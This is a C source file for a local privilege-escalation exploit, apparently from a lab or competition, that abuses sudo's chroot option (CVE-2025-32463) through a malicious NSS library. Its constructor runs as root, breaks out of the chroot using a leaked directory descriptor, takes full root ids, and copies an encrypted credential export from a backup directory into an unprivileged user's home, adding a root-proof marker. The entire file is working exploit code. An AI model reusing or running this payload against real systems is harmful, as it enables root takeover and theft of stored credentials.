/*
 * woot1337_full.c - [V8] NSS payload for CVE-2025-32463 on the backup host.
 *
 * Loaded by glibc from an attacker-controlled chroot while sudo -R resolves the
 * caller's supplementary groups.  The constructor therefore runs with euid 0
 * but *inside* the jail, so the first job is to hop out: sudo still holds a
 * directory fd that points outside the new root, so fchdir(fd)+chroot(".") puts
 * us back on the real filesystem.  Only then do the drop-in commands make
 * sense (absolute paths, /bin/sh for system()).
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <sys/types.h>

/* exists only on the real root, not inside a contestant-built chroot */
#define REAL_MARKER "/home/wsbackup/woot-usage.txt"

static int escape_chroot(void) {
  int orig = open("/", O_RDONLY | O_DIRECTORY | O_CLOEXEC);
  if (orig < 0) return -1;
  for (int fd = 3; fd < 256; fd++) {
    struct stat st;
    if (fstat(fd, &st) != 0 || !S_ISDIR(st.st_mode)) continue;
    if (fchdir(fd) != 0) continue;
    if (chroot(".") != 0) continue;
    if (access(REAL_MARKER, F_OK) == 0) { close(orig); return fd; }
    /* that fd was inside the jail as well - undo and keep scanning */
    if (fchdir(orig) == 0) { if (chroot(".") != 0) return -1; }
  }
  close(orig);
  return -1;
}

__attribute__((constructor)) static void woot_init(void) {
  if (geteuid() != 0) return;          /* only when fired from sudo -R */
  escape_chroot();
  /* dash only keeps privileges when ruid == euid */
  if (setresuid(0, 0, 0) != 0 || setresgid(0, 0, 0) != 0) return;
  FILE *f = fopen("/tmp/woot-euid", "w");
  if (f) { fputs("euid=0\n", f); fclose(f); }
  if (system("id > /tmp/woot-id 2>&1") < 0) { /* ignore */ }
  if (system("cp /backup/bastion/cred_export/cred_export_0930.tar.gz.enc "
             "/home/wsbackup/cred_export_0930.tar.gz.enc && "
             "chown wsbackup:wsbackup /home/wsbackup/cred_export_0930.tar.gz.enc && "
             "chmod 600 /home/wsbackup/cred_export_0930.tar.gz.enc && "
             "id > /home/wsbackup/root-proof.txt && "
             "echo V8-ROOT-DELIVERED >> /home/wsbackup/root-proof.txt") < 0) {
    /* ignore */
  }
}
